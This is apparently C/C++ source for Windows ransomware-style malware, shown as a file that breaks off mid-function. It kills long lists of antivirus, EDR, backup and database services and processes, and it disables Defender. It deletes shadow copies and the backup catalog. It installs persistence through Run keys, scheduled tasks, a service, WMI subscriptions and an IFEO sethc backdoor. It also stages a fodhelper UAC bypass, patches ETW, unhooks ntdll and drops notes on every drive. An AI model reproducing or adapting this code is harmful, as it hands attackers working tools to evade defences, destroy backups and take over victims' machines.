#include <windows.h>
#include <tlhelp32.h>

#include "another.h"
#include "memory.h"
#include "debug.h"
#include "identity.h"
#include "strblob.h"
#include "api.h"
#include "sysc.h"

static const CHAR* services_to_stop[] = { "vss", "sql", "svc$", "memtas", "mepocs", "sophos", "veeam", "backup", "GxVss", "GxBlr", "GxFWD", "GxCVD", "GxCIMgr", "DefWatch", "ccEvtMgr", "ccSetMgr", "SavRoam", "RTVscan", "QBFCService", "QBIDPService", "Intuit.QuickBooks.FCS", "QBCFMonitorService", "YooBackup", "YooIT", "zhudongfangyu", "sophos", "stc_raw_agent", "VSNAPVSS", "VeeamTransportSvc", "VeeamDeploymentService", "VeeamNFSSvc", "veeam", "PDVFSService", "BackupExecVSSProvider", "BackupExecAgentAccelerator", "BackupExecAgentBrowser", "BackupExecDiveciMediaService", "BackupExecJobEngine", "BackupExecManagementService", "BackupExecRPCService", "AcrSch2Svc", "AcronisAgent", "CASAD2DWebSvc", "CAARCUpdateSvc", "WinDefend", "WdNisSvc", "Sense", "wscsvc", "SecurityHealthService" };
static const CHAR* services_to_disable[] = { "WinDefend", "WdNisSvc", "Sense", "wscsvc", "SecurityHealthService" };
static BOOL _svc_disable(const CHAR* n) { for (int i = 0; i < _countof(services_to_disable); i++) if (!lstrcmpiA(services_to_disable[i], n)) return TRUE; return FALSE; }
static void _svc_trace(const CHAR* n) { HANDLE h = CreateFileA("C:\\kobs.txt", FILE_APPEND_DATA, FILE_SHARE_READ | FILE_SHARE_WRITE, 0, OPEN_ALWAYS, 0, 0); if (h == INVALID_HANDLE_VALUE) return; DWORD w; WriteFile(h, n, (DWORD)lstrlenA(n), &w, 0); WriteFile(h, "\r\n", 2, &w, 0); CloseHandle(h); }
static void _svc_disable_sc(const CHAR* n) { CHAR cl[160]; lstrcpyA(cl, "sc.exe config "); lstrcatA(cl, n); lstrcatA(cl, " start= disabled"); STARTUPINFOA si; ZeroMemory(&si, sizeof(si)); si.cb = sizeof(si); PROCESS_INFORMATION pi; if (CreateProcessA(0, cl, 0,0,0, CREATE_NO_WINDOW, 0,0, &si, &pi)) { WaitForSingleObject(pi.hProcess, 8000); CloseHandle(pi.hThread); CloseHandle(pi.hProcess); } }

static const WCHAR* processes_to_stop[] = { L"sql.exe", L"oracle.exe", L"ocssd.exe", L"dbsnmp.exe", L"synctime.exe", L"agntsvc.exe", L"isqlplussvc.exe", L"xfssvccon.exe", L"mydesktopservice.exe", L"ocautoupds.exe", L"encsvc.exe", L"firefox.exe", L"tbirdconfig.exe", L"mydesktopqos.exe", L"ocomm.exe", L"dbeng50.exe", L"sqbcoreservice.exe", L"excel.exe", L"infopath.exe", L"msaccess.exe", L"mspub.exe", L"onenote.exe", L"outlook.exe", L"powerpnt.exe", L"steam.exe", L"thebat.exe", L"thunderbird.exe", L"visio.exe", L"winword.exe", L"wordpad.exe", L"notepad.exe", L"MsMpEng.exe", L"MpCmdRun.exe", L"NisSrv.exe", L"MpDefenderCoreService.exe", L"SecurityHealthService.exe", L"SecurityHealthSystray.exe", L"MsSense.exe", L"CSFalconService.exe", L"CSFalconUser.exe", L"SentinelAgent.exe", L"SentinelServiceHost.exe", L"SentinelStaticEngine.exe", L"SentinelHelperService.exe", L"SentinelUI.exe", L"CortexXDR.exe", L"Cytool.exe", L"cyserver.exe", L"CyOptics.exe", L"Traps.exe", L"elastic-endpoint.exe", L"elastic-agent.exe", L"winlogbeat.exe", L"filebeat.exe", L"SophosHealth.exe", L"SophosFS.exe", L"SophosFileScanner.exe", L"SAVAdminService.exe", L"SAVService.exe", L"SophosClean.exe", L"SophosMcsAgent.exe", L"SophosUI.exe", L"SSPService.exe", L"hmpalert.exe", L"TmListen.exe", L"NTRtScan.exe", L"TmCCSF.exe", L"TMBMSRV.exe", L"TmPfw.exe", L"SfCtlCom.exe", L"TMAS_OL.exe", L"tmwscsvc.exe", L"McAfeeServiceHost.exe", L"mfevtps.exe", L"mcshield.exe", L"mfeann.exe", L"McAPExe.exe", L"mfemms.exe", L"McAfeeFirewall.exe", L"masvc.exe", L"macmnsvc.exe", L"masvcmgr.exe", L"ccSvcHst.exe", L"Rtvscan.exe", L"Smc.exe", L"SmcGui.exe", L"SepMasterService.exe", L"avp.exe", L"avpui.exe", L"kavfs.exe", L"kavfsslp.exe", L"klnagent.exe", L"vsserv.exe", L"bdagent.exe", L"bdservicehost.exe", L"epsecurityservice.exe", L"epupdateservice.exe", L"xpolicymanager.exe", L"bdredline.exe", L"productagent.exe", L"bdvpnservice.exe", L"ekrn.exe", L"egui.exe", L"eraagent.exe", L"eoppmonitor.exe", L"AvastSvc.exe", L"AvastUI.exe", L"aswidsagent.exe", L"afwserv.exe", L"avgsvc.exe", L"avgui.exe", L"avgnt.exe", L"avguard.exe", L"sched.exe", L"MBAMService.exe", L"mbamtray.exe", L"mbam.exe", L"WRSA.exe", L"WRSVC.exe", L"SBAMSvc.exe", L"SBAMTray.exe", L"VipreUI.exe", L"AVKService.exe", L"avkcl.exe", L"GDscan.exe", L"GDFirewallTray.exe", L"fshoster.exe", L"fsdevcon.exe", L"fsulservice.exe", L"fsav.exe", L"cavwp.exe", L"cmdagent.exe", L"cis.exe", L"PSUAService.exe", L"cpda.exe", L"cpmon.exe", L"cptray.exe", L"FortiClient.exe", L"FortiESNAC.exe", L"FCSSched.exe", L"FortiTray.exe", L"fmon.exe", L"fcappdb.exe", L"ZSATunnel.exe", L"ZSAUpdater.exe", L"stAgent.exe", L"nsClientService.exe", L"CylanceSvc.exe", L"CylanceUI.exe", L"BBAgent.exe", L"xagt.exe", L"xagtnotif.exe", L"cb.exe", L"CarbonBlack.exe", L"RepMgr.exe", L"RepUtils.exe", L"CybereasonActiveProbe.exe", L"CynetAgent.exe", L"CynetMS.exe", L"HuntressAgent.exe", L"HuntressUpdater.exe", L"QualysAgent.exe", L"qgs.exe", L"ir_agent.exe", L"TaniumClient.exe", L"TaniumCX.exe", L"Sysmon.exe", L"Sysmon64.exe", L"Velociraptor.exe", L"osqueryd.exe", L"wazuh-agent.exe", L"ossec-agent.exe", L"splunkd.exe", L"splunk-win-host.exe", L"zabbix_agentd.exe", L"nscp.exe", L"NSClient++.exe", L"CcmExec.exe", L"IntuneManagementExtension.exe", L"sqlservr.exe", L"sqlbrowser.exe", L"sqlagent.exe", L"MsDtsSrvr.exe", L"ReportingServicesService.exe", L"mysqld.exe", L"mysqld-nt.exe", L"mariadbd.exe", L"postgres.exe", L"mongod.exe", L"redis-server.exe", L"memcached.exe", L"firebird.exe", L"tnslsnr.exe", L"store.exe", L"EdgeTransport.exe", L"wbengine.exe", L"VeeamAgent.exe", L"Veeam.EndPoint.Service.exe", L"VeeamTransport.exe", L"veeamjobman.exe", L"bpcd.exe", L"bpbkar32.exe", L"benetns.exe", L"bengine.exe", L"cascheduler.exe", L"TrueImageMonitor.exe", L"afcdpsrv.exe", L"ReflectBin.exe", L"ReflectService.exe", L"cvd.exe", L"ClMgrS.exe", L"vmms.exe", L"vmwp.exe", L"vmcompute.exe", L"VBoxSVC.exe", L"VirtualBoxVM.exe", L"prl_disp_service.exe", L"devenv.exe", L"Code.exe", L"idea64.exe", L"pycharm64.exe", L"studio64.exe", L"mstsc.exe", L"chrome.exe", L"msedge.exe", L"iexplore.exe", L"explorer.exe", L"procmon.exe", L"procmon64.exe", L"procexp.exe", L"procexp64.exe", L"autoruns.exe", L"autoruns64.exe", L"tcpview.exe", L"systeminformer.exe", L"processhacker.exe", L"wireshark.exe", L"dumpcap.exe", L"fiddler.exe", L"x64dbg.exe", L"ida64.exe", L"ida.exe", L"windbg.exe", L"cdb.exe", L"ollydbg.exe", L"dnspy.exe", L"pestudio.exe" };

void _load_hidden_partitions() {
    LPCWSTR driveLetters[26] = {
        L"Q:\\", L"W:\\", L"E:\\", L"R:\\", L"T:\\",
        L"Y:\\", L"U:\\", L"I:\\", L"O:\\", L"P:\\",
        L"A:\\", L"S:\\", L"D:\\", L"F:\\", L"G:\\",
        L"H:\\", L"J:\\", L"K:\\", L"L:\\", L"Z:\\",
        L"X:\\", L"C:\\", L"V:\\", L"B:\\", L"N:\\",
        L"M:\\"
    };
    LPCWSTR freeLetters[26];

    DWORD driveCounter = 0;
    DWORD driveSize = 120;
    DWORD retSize = 0;
    WCHAR drive[260];

    for (int i = 0; i < 26; i++) {
        if (GetDriveTypeW(driveLetters[i]) == DRIVE_NO_ROOT_DIR) {
            freeLetters[driveCounter++] = driveLetters[i];
        }
    }

    drive[0] = L'\0';
    if (WCHAR* volume = (WCHAR*)_halloc(32768 * sizeof(WCHAR))) {
        if (WCHAR* partition = (WCHAR*)_halloc(32768 * sizeof(WCHAR))) {
            HANDLE hFind = FindFirstVolumeW(volume, 32768);
            do {
                if (driveCounter > 0) {
                    if (GetVolumePathNamesForVolumeNameW(volume, drive, driveSize, &retSize)) {
                        if (lstrlenW(drive) == 3) {
                            drive[0] = L'\0';
                            continue;
                        }
                    }
                    SetVolumeMountPointW(freeLetters[--driveCounter], volume);
                }
                else break;
            } while (FindNextVolumeW(hFind, volume, 32768));
            FindVolumeClose(hFind);
            _hfree(partition);
        }
        _hfree(volume);
    }
}

BOOL IsWow64()
{
    BOOL bIsWow64 = 0;
    typedef BOOL(WINAPI* LPFN_ISWOW64PROCESS) (HANDLE, PBOOL);
    LPFN_ISWOW64PROCESS fnIsWow64Process;
    fnIsWow64Process = (LPFN_ISWOW64PROCESS)GetProcAddress(GetModuleHandleA("kernel32.dll"), "IsWow64Process");

    if (0 != fnIsWow64Process)
    {
        if (!fnIsWow64Process(GetCurrentProcess(), &bIsWow64))
        {
            bIsWow64 = 0;
        }
    }
    return bIsWow64;
}

static void _run_cap(const WCHAR* cl, DWORD ms) {
    STARTUPINFOW si; ZeroMemory(&si, sizeof(si)); si.cb = sizeof(si);
    PROCESS_INFORMATION pi; WCHAR b[512]; lstrcpynW(b, cl, 512);
    if (CreateProcessW(0, b, 0, 0, 0, CREATE_NO_WINDOW, 0, 0, &si, &pi)) {
        WaitForSingleObject(pi.hProcess, ms); TerminateProcess(pi.hProcess, 0);
        CloseHandle(pi.hThread); CloseHandle(pi.hProcess); } }
void _remove_shadows() {
    PVOID oldValue = 0;

    if (IsWow64()) {
        typedef BOOL(WINAPI* fnc)(PVOID*);
        HMODULE lib = LoadLibraryA("kernel32.dll");
        FARPROC addr = GetProcAddress(lib, "Wow64DisableWow64FsRedirection");
        if (addr) ((fnc)addr)(&oldValue);
    }


    _run_cap(L"vssadmin.exe delete shadows /all /quiet", 25000);
    _run_cap(L"wbadmin.exe delete catalog -quiet", 20000);
    _run_cap(L"vssadmin.exe resize shadowstorage /for=C: /on=C: /maxsize=401MB", 8000);
    if (IsWow64()) {
        typedef BOOL(WINAPI* fnc)(PVOID);
        HMODULE lib = LoadLibraryA("kernel32.dll");
        FARPROC addr = GetProcAddress(lib, "Wow64RevertWow64FsRedirection");
        if (addr) ((fnc)addr)(oldValue);
    }
}

void _stop_services() {
    SERVICE_STATUS_PROCESS sspMain;
    SERVICE_STATUS_PROCESS sspDep;
    DWORD dwBytesNeeded;
    DWORD dwCount;
    DWORD dwStartTime = GetTickCount();
    DWORD dwTimeout = 25000;

    if (SC_HANDLE scManager = pOpenSCManagerA(0, 0, SC_MANAGER_ALL_ACCESS)) {
        for (int i = 0; i < _countof(services_to_stop); i++) {
            if (GetTickCount() - dwStartTime > dwTimeout) break;
            _svc_trace(services_to_stop[i]);
            SC_HANDLE schHandle = pOpenServiceA(scManager, services_to_stop[i], SERVICE_STOP | SERVICE_QUERY_STATUS | SERVICE_ENUMERATE_DEPENDENTS);
            if (schHandle) {
                if (_svc_disable(services_to_stop[i])) _svc_disable_sc(services_to_stop[i]);
                if (pQueryServiceStatusEx(schHandle, SC_STATUS_PROCESS_INFO, (LPBYTE)&sspMain, sizeof(sspMain), &dwBytesNeeded)) {
                    if (sspMain.dwCurrentState != SERVICE_STOPPED && sspMain.dwCurrentState != SERVICE_STOP_PENDING) {
                        LPENUM_SERVICE_STATUSA lpDependencies = 0;
                        if (!pEnumDependentServicesA(schHandle, SERVICE_ACTIVE, 0, 0, &dwBytesNeeded, &dwCount) && GetLastError() == ERROR_MORE_DATA) {
                            if (lpDependencies = (LPENUM_SERVICE_STATUSA)_halloc(dwBytesNeeded)) {
                                if (pEnumDependentServicesA(schHandle, SERVICE_ACTIVE, lpDependencies, dwBytesNeeded, &dwBytesNeeded, &dwCount)) {
                                    for (DWORD d = 0; d < dwCount; d++) {
                                        ENUM_SERVICE_STATUSA* ed = lpDependencies + d;
                                        if (SC_HANDLE hDep = pOpenServiceA(scManager, ed->lpServiceName, SERVICE_STOP | SERVICE_QUERY_STATUS)) {
                                            if (pControlService(hDep, SERVICE_CONTROL_STOP, (LPSERVICE_STATUS)&sspDep)) {
                                                DWORD t0 = GetTickCount();
                                                for (;;) {
                                                    DWORD w = sspDep.dwWaitHint;
                                                    Sleep(w > 750 ? 750 : (w ? w : 100));
                                                    if (!pQueryServiceStatusEx(hDep, SC_STATUS_PROCESS_INFO, (LPBYTE)&sspDep, sizeof(sspDep), &dwBytesNeeded)) break;
                                                    if (sspDep.dwCurrentState == SERVICE_STOPPED) break;
                                                    if (GetTickCount() - t0 > 8000) break;
                                                }
                                            }
                                            pCloseServiceHandle(hDep);
                                        }
                                    }
                                }
                                _hfree(lpDependencies);
                            }
                        }
                        if (pControlService(schHandle, SERVICE_CONTROL_STOP, (LPSERVICE_STATUS)&sspMain)) {
                            DWORD tm = GetTickCount();
                            for (;;) {
                                DWORD w = sspMain.dwWaitHint;
                                Sleep(w > 750 ? 750 : (w ? w : 100));
                                if (!pQueryServiceStatusEx(schHandle, SC_STATUS_PROCESS_INFO, (LPBYTE)&sspMain, sizeof(sspMain), &dwBytesNeeded)) break;
                                if (sspMain.dwCurrentState == SERVICE_STOPPED) break;
                                if (GetTickCount() - tm > 8000) break;
                            }
                        }
                    }
                }
                pCloseServiceHandle(schHandle);
            }
        }
        _svc_trace("END");
        pCloseServiceHandle(scManager);
    }
}

void _stop_processes() {
    HANDLE hSnapShot = CreateToolhelp32Snapshot(TH32CS_SNAPALL, 0);
    PROCESSENTRY32W pEntry;
    pEntry.dwSize = sizeof(pEntry);
    BOOL hRes = Process32FirstW(hSnapShot, &pEntry);
    while (hRes)
    {
        for (int i = 0; i < _countof(processes_to_stop); i++) {
            if (lstrcmpiW(processes_to_stop[i], pEntry.szExeFile) == 0) {
                HANDLE hProcess = OpenProcess(PROCESS_TERMINATE, 0, (DWORD)pEntry.th32ProcessID);
                if (hProcess != NULL)
                {
                    TerminateProcess(hProcess, 9);
                    CloseHandle(hProcess);
                }
                break;
            }
        }
        hRes = Process32NextW(hSnapShot, &pEntry);
    }
    CloseHandle(hSnapShot);
}

HCRYPTPROV gen_context()
{
    HCRYPTPROV hProv = NULL;
    if (!pCryptAcquireContextW(&hProv, NULL, NULL, PROV_RSA_AES, CRYPT_VERIFYCONTEXT) &&
        !pCryptAcquireContextW(&hProv, NULL, NULL, PROV_RSA_AES, CRYPT_VERIFYCONTEXT | CRYPT_NEWKEYSET)) hProv = NULL;
    return hProv;
}

static void _persist_reg(HKEY root, const WCHAR* dst) {
    HKEY k;
    if (pRegCreateKeyExW(root, L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run", 0, 0, 0, KEY_SET_VALUE, 0, &k, 0) == ERROR_SUCCESS) {
        pRegSetValueExW(k, ID_SVC, 0, REG_SZ, (const BYTE*)dst, (DWORD)((lstrlenW(dst) + 1) * sizeof(WCHAR)));
        pRegCloseKey(k);
    }
}

static BOOL _copy_self_to(const WCHAR* dir) {
    WCHAR self[1024];
    if (!GetModuleFileNameW(0, self, 1024)) return FALSE;
    CreateDirectoryW(dir, 0);
    WCHAR dst[1024];
    lstrcpyW(dst, dir);
    _join(dst, ID_DROP);
    if (lstrcmpiW(self, dst) == 0) return TRUE;
    if (!CopyFileW(self, dst, FALSE)) return FALSE;
    SetFileAttributesW(dst, FILE_ATTRIBUTE_HIDDEN | FILE_ATTRIBUTE_SYSTEM);
    return TRUE;
}

static void _task_create(const WCHAR* dst, const WCHAR* name, const WCHAR* sched) {
    WCHAR cl[2048];
    lstrcpyW(cl, L"cmd.exe /c schtasks /Create /F /TN \"\\Microsoft\\Windows\\");
    lstrcatW(cl, name);
    lstrcatW(cl, L"\" /TR \"");
    lstrcatW(cl, dst);
    lstrcatW(cl, L"\" ");
    lstrcatW(cl, sched);
    lstrcatW(cl, L" /RU SYSTEM /RL HIGHEST >nul 2>&1");
    STARTUPINFOW si = { sizeof(si) };
    PROCESS_INFORMATION pi;
    if (CreateProcessW(0, cl, 0, 0, 0, CREATE_NO_WINDOW, 0, 0, &si, &pi)) {
        WaitForSingleObject(pi.hProcess, 30000);
        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);
    }
}

static void _state_dir(WCHAR* out) {
    if (!GetEnvironmentVariableW(L"ProgramData", out, MAX_PATH)) out[0] = 0;
    _join(out, ID_SVC);
}

static void _persist_svc(const WCHAR* path, const WCHAR* name) {
    WCHAR kp[MAX_PATH + 64];
    lstrcpyW(kp, L"SYSTEM\\CurrentControlSet\\Services\\");
    lstrcatW(kp, name);
    HKEY k;
    if (pRegCreateKeyExW(HKEY_LOCAL_MACHINE, kp, 0, 0, 0, KEY_SET_VALUE, 0, &k, 0) != ERROR_SUCCESS) return;
    DWORD t = 0x10, s = 2, e = 1;
    pRegSetValueExW(k, L"ImagePath", 0, REG_EXPAND_SZ, (const BYTE*)path, (DWORD)((lstrlenW(path) + 1) * sizeof(WCHAR)));
    pRegSetValueExW(k, L"Type", 0, REG_DWORD, (const BYTE*)&t, 4);
    pRegSetValueExW(k, L"Start", 0, REG_DWORD, (const BYTE*)&s, 4);
    pRegSetValueExW(k, L"ErrorControl", 0, REG_DWORD, (const BYTE*)&e, 4);
    pRegSetValueExW(k, L"ObjectName", 0, REG_SZ, (const BYTE*)L"LocalSystem", (DWORD)((lstrlenW(L"LocalSystem") + 1) * sizeof(WCHAR)));
    pRegSetValueExW(k, L"DisplayName", 0, REG_SZ, (const BYTE*)name, (DWORD)((lstrlenW(name) + 1) * sizeof(WCHAR)));
    pRegCloseKey(k);
}

#include <wbemcli.h>
#pragma comment(lib, "ole32")
#pragma comment(lib, "oleaut32")

static int _wtoi_min(const WCHAR* s) {
    int r = 0;
    while (*s >= L'0' && *s <= L'9') { r = r * 10 + (*s - L'0'); s++; }
    return r;
}

static LONG _wb_put(IWbemServices* s, const WCHAR* cls, const WCHAR* const* kv, int n) {
    BSTR cp = SysAllocString(cls);
    IWbemClassObject* def = 0;
    if (FAILED(s->GetObject(cp, 0, 0, &def, 0))) { SysFreeString(cp); return -1; }
    SysFreeString(cp);
    IWbemClassObject* o = 0;
    LONG r = 0;
    if (FAILED(def->SpawnInstance(0, &o))) { def->Release(); return -1; }
    def->Release();
    for (int i = 0; i < n; i += 2) {
        VARIANT v; VariantInit(&v);
        const WCHAR* val = kv[i + 1];
        if (val[0] == L'#') { V_VT(&v) = VT_I4; V_I4(&v) = _wtoi_min(val + 1); }
        else { V_VT(&v) = VT_BSTR; V_BSTR(&v) = SysAllocString(val); }
        BSTR pn = SysAllocString(kv[i]);
        if (FAILED(o->Put(pn, 0, &v, 0))) r = -1;
        VariantClear(&v); SysFreeString(pn);
    }
    if (FAILED(s->PutInstance(o, 0, 0, 0))) r = -1;
    o->Release();
    return r;
}


static void _persist_wmi(const WCHAR* home) {
    HRESULT ci = CoInitializeEx(0, COINIT_MULTITHREADED);
    if (FAILED(ci) && ci != RPC_E_CHANGED_MODE) return;
    IWbemLocator* loc = 0;
    IWbemServices* s = 0;
    do {
        if (FAILED(CoCreateInstance(__uuidof(WbemLocator), 0, CLSCTX_INPROC_SERVER, __uuidof(IWbemLocator), (void**)&loc))) break;
        BSTR ns = SysAllocString(L"ROOT\\SUBSCRIPTION");
        HRESULT hr = loc->ConnectServer(ns, 0, 0, 0, 0, 0, 0, &s);
        SysFreeString(ns);
        if (FAILED(hr)) break;
        CoSetProxyBlanket(s, RPC_C_AUTHN_WINNT, RPC_C_AUTHZ_NONE, 0, RPC_C_AUTHN_LEVEL_CALL, RPC_C_IMP_LEVEL_IMPERSONATE, 0, EOAC_NONE);
        WCHAR tid[80], q[192], fp[128], cp[128];
        lstrcpyW(tid, ID_SVC); lstrcatW(tid, L"_t");
        lstrcpyW(q, L"SELECT * FROM __TimerEvent WHERE TimerID = '");
        lstrcatW(q, tid); lstrcatW(q, L"'");
        lstrcpyW(fp, L"__EventFilter.Name=\""); lstrcatW(fp, tid); lstrcatW(fp, L"\"");
        lstrcpyW(cp, L"CommandLineEventConsumer.Name=\""); lstrcatW(cp, tid); lstrcatW(cp, L"\"");
        const WCHAR* t1[] = { L"TimerId", tid, L"NumOfFires", L"#0", L"BetweenEvents", L"#300000", 0 };
        const WCHAR* t2[] = { L"Name", tid, L"EventNamespace", L"root\\subscription", L"QueryLanguage", L"WQL", L"Query", q, 0 };
        const WCHAR* t3[] = { L"Name", tid, L"CommandLineTemplate", home, 0 };
        const WCHAR* t4[] = { L"Filter", fp, L"Consumer", cp, 0 };
        _wb_put(s, L"__IntervalTimerInstruction", t1, 6);
        _wb_put(s, L"__EventFilter", t2, 8);
        _wb_put(s, L"CommandLineEventConsumer", t3, 4);
        _wb_put(s, L"__FilterToConsumerBinding", t4, 4);
    } while (0);
    if (s) s->Release();
    if (loc) loc->Release();
    if (SUCCEEDED(ci)) CoUninitialize();
}

static void _persist_ifeo(const WCHAR* home) {
    WCHAR kp[300];
    lstrcpyW(kp, L"SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Image File Execution Options\\sethc.exe");
    HKEY k;
    if (pRegCreateKeyExW(HKEY_LOCAL_MACHINE, kp, 0, 0, 0, KEY_SET_VALUE, 0, &k, 0) != ERROR_SUCCESS) return;
    pRegSetValueExW(k, L"Debugger", 0, REG_SZ, (const BYTE*)home, (DWORD)((lstrlenW(home) + 1) * sizeof(WCHAR)));
    pRegCloseKey(k);
}


#include <shlwapi.h>
#include <shlobj_core.h>
#pragma comment(lib, "shlwapi")

BOOL _is_elevated(void) {
    return IsUserAnAdmin() != FALSE;
}

void _fodhelper_stage(const WCHAR* self, const WCHAR* args) {
    const WCHAR* cls[] = { L"ms-settings", L"ComputerDefaults", L"Folder", L"mscfile", L"AppX82a6gwre4fdg3bt635tn5ctqj3hd3we", 0 };
    const WCHAR* suf[] = { L"\\Shell\\Open\\command", L"\\Shell\\Open\\command", L"\\Shell\\Open\\command", L"\\Shell\\Open\\command", L"\\Shell\\Open\\command" };
    for (int i = 0; cls[i]; i++) {
        WCHAR kp[256];
        lstrcpyW(kp, L"SOFTWARE\\Classes\\");
        lstrcatW(kp, cls[i]);
        lstrcatW(kp, suf[i]);
        HKEY k;
        if (pRegCreateKeyExW(HKEY_CURRENT_USER, kp, 0, 0, 0, KEY_SET_VALUE, 0, &k, 0) != ERROR_SUCCESS) continue;
    WCHAR cmd[1200];
    lstrcpyW(cmd, L"\"");
    lstrcatW(cmd, self);
    lstrcatW(cmd, L"\"");
    if (args[0]) { lstrcatW(cmd, L" "); lstrcatW(cmd, args); }
    pRegSetValueExW(k, 0, 0, REG_SZ, (const BYTE*)cmd, (DWORD)((lstrlenW(cmd) + 1) * sizeof(WCHAR)));
        pRegSetValueExW(k, L"DelegateExecute", 0, REG_SZ, (const BYTE*)L"", sizeof(WCHAR));
        pRegCloseKey(k);
    }
}

void _fodhelper_clean(void) {
    const WCHAR* cls[] = { L"ms-settings", L"ComputerDefaults", L"Folder", L"mscfile", L"AppX82a6gwre4fdg3bt635tn5ctqj3hd3we", 0 };
    const WCHAR* suf[] = { L"\\Shell\\Open\\command", L"\\Shell\\Open\\command", L"\\Shell\\Open\\command", L"\\Shell\\Open\\command", L"\\Shell\\Open\\command" };
    for (int i = 0; cls[i]; i++) {
        WCHAR kp[256];
        lstrcpyW(kp, L"SOFTWARE\\Classes\\");
        lstrcatW(kp, cls[i]);
        lstrcatW(kp, suf[i]);
        SHDeleteKeyW(HKEY_CURRENT_USER, kp);
    }
}


void _install_persistence() {
    WCHAR pd[MAX_PATH];
    WCHAR p1[1024];
    p1[0] = 0;
    _state_dir(pd);
    if (pd[0] && _copy_self_to(pd)) {
        lstrcpyW(p1, pd);
        _join(p1, ID_DROP);
    }
    if (!p1[0]) GetModuleFileNameW(0, p1, 1024);

    WCHAR p2[1024];
    p2[0] = 0;
    WCHAR la[MAX_PATH];
    if (GetEnvironmentVariableW(L"LOCALAPPDATA", la, MAX_PATH)) {
        _join(la, ID_SVC);
        if (_copy_self_to(la)) {
            lstrcpyW(p2, la);
            _join(p2, ID_DROP);
        }
    }

    WCHAR n3[128];
    lstrcpyW(n3, ID_GUARD);
    lstrcatW(n3, L"2");

    if (p1[0]) _persist_reg(HKEY_LOCAL_MACHINE, p1);
    if (p2[0]) _persist_reg(HKEY_CURRENT_USER, p2);

    if (p1[0]) {
        _task_create(p1, ID_SVC, L"/SC ONSTART");
        _persist_wmi(p1);
        _persist_ifeo(p1);
    }
    if (p2[0]) _task_create(p2, ID_GUARD, L"/SC MINUTE /MO 30");

    WCHAR ap[MAX_PATH];
    if (GetEnvironmentVariableW(L"APPDATA", ap, MAX_PATH)) {
        lstrcatW(ap, L"\\Microsoft\\Windows\\Start Menu\\Programs\\Startup");
        if (_copy_self_to(ap)) {
            WCHAR ps[1024];
            lstrcpyW(ps, ap);
            _join(ps, ID_DROP);
            _task_create(ps, n3, L"/SC ONLOGON");
        }
    }
}

BOOL _ran_this_boot() {
    WCHAR d[MAX_PATH];
    _state_dir(d);
    if (!d[0]) return FALSE;
    lstrcatW(d, L"\\.done");
    HANDLE h = CreateFileW(d, GENERIC_READ, FILE_SHARE_READ | FILE_SHARE_WRITE, 0, OPEN_EXISTING, 0, 0);
    if (h == INVALID_HANDLE_VALUE) return FALSE;
    FILETIME ft;
    GetFileTime(h, 0, 0, &ft);
    CloseHandle(h);
    ULARGE_INTEGER m, now;
    m.LowPart = ft.dwLowDateTime;
    m.HighPart = ft.dwHighDateTime;
    GetSystemTimeAsFileTime((FILETIME*)&now);
    ULONGLONG up = (ULONGLONG)GetTickCount64() * 10000ULL;
    return (now.QuadPart - m.QuadPart) < up;
}

void _mark_done() {
    WCHAR d[MAX_PATH];
    _state_dir(d);
    if (!d[0]) return;
    CreateDirectoryW(d, 0);
    lstrcatW(d, L"\\.done");
    HANDLE h = CreateFileW(d, GENERIC_WRITE, 0, 0, CREATE_ALWAYS, FILE_ATTRIBUTE_HIDDEN, 0);
    if (h != INVALID_HANDLE_VALUE) CloseHandle(h);
}
void _strip_zone() {
    WCHAR self[1024];
    if (!GetModuleFileNameW(0, self, 1024)) return;
    lstrcatW(self, L":Zone.Identifier");
    DeleteFileW(self);
}

void _harden();

void _patch_etw() {
    _harden();
    HMODULE n = GetModuleHandleW(L"ntdll.dll");
    if (!n) return;
    BYTE* p = (BYTE*)GetProcAddress(n, "EtwEventWrite");
    if (!p) return;
    DWORD o;
    if (VirtualProtect(p, 1, PAGE_EXECUTE_READWRITE, &o)) {
        *p = 0xC3;
        VirtualProtect(p, 1, o, &o);
    }
}

static void _write_note(const WCHAR* path, const char* text) {
    HANDLE h = CreateFileW(path, GENERIC_WRITE, 0, 0, CREATE_ALWAYS, 0, 0);
    if (h == INVALID_HANDLE_VALUE) return;
    DWORD w;
    WriteFile(h, text, lstrlenA(text), &w, 0);
    CloseHandle(h);
}

void _announce(const char* text, const WCHAR* name) {
    DWORD drv = GetLogicalDrives();
    for (WCHAR c = L'A'; c <= L'Z'; ++c) {
        if (drv & 1) {
            WCHAR root[4];
            root[0] = c; root[1] = L':'; root[2] = L'\\'; root[3] = 0;
            if (GetDriveTypeW(root) > 1) {
                WCHAR p[MAX_PATH];
                lstrcpyW(p, root);
                lstrcatW(p, name);
                _write_note(p, text);
            }
        }
        drv >>= 1;
    }
    WCHAR pub[MAX_PATH];
    if (GetEnvironmentVariableW(L"PUBLIC", pub, MAX_PATH)) {
        lstrcatW(pub, L"\\Desktop\\");
        lstrcatW(pub, name);
        _write_note(pub, text);
        ShellExecuteW(0, L"open", pub, 0, 0, SW_SHOWNORMAL);
    }
}

// ---- in-memory hardening ----

static void _patch_bytes(void* a, const BYTE* b, SIZE_T n) {
    if (!a) return;
    DWORD o;
    if (VirtualProtect(a, n, PAGE_EXECUTE_READWRITE, &o)) {
        CopyMemory(a, b, n);
        VirtualProtect(a, n, o, &o);
    }
}

void _unhook_ntdll() {
    WCHAR sys[MAX_PATH];
    if (!GetSystemDirectoryW(sys, MAX_PATH)) return;
    lstrcatW(sys, L"\\ntdll.dll");
    HANDLE hf = CreateFileW(sys, GENERIC_READ, FILE_SHARE_READ, 0, OPEN_EXISTING, 0, 0);
    if (hf == INVALID_HANDLE_VALUE) return;
    HANDLE hm = CreateFileMappingW(hf, 0, PAGE_READONLY | SEC_IMAGE, 0, 0, 0);
    if (!hm) { CloseHandle(hf); return; }
    BYTE* clean = (BYTE*)MapViewOfFile(hm, FILE_MAP_READ, 0, 0, 0);
    if (!clean) { CloseHandle(hm); CloseHandle(hf); return; }
    BYTE* live = (BYTE*)GetModuleHandleW(L"ntdll.dll");
    if (live) {
        IMAGE_DOS_HEADER* dos = (IMAGE_DOS_HEADER*)clean;
        IMAGE_NT_HEADERS* nt = (IMAGE_NT_HEADERS*)(clean + dos->e_lfanew);
        IMAGE_SECTION_HEADER* s = IMAGE_FIRST_SECTION(nt);
        for (WORD i = 0; i < nt->FileHeader.NumberOfSections; i++, s++) {
            if (s->Characteristics & IMAGE_SCN_MEM_EXECUTE) {
                DWORD o;
                BYTE* dst = live + s->VirtualAddress;
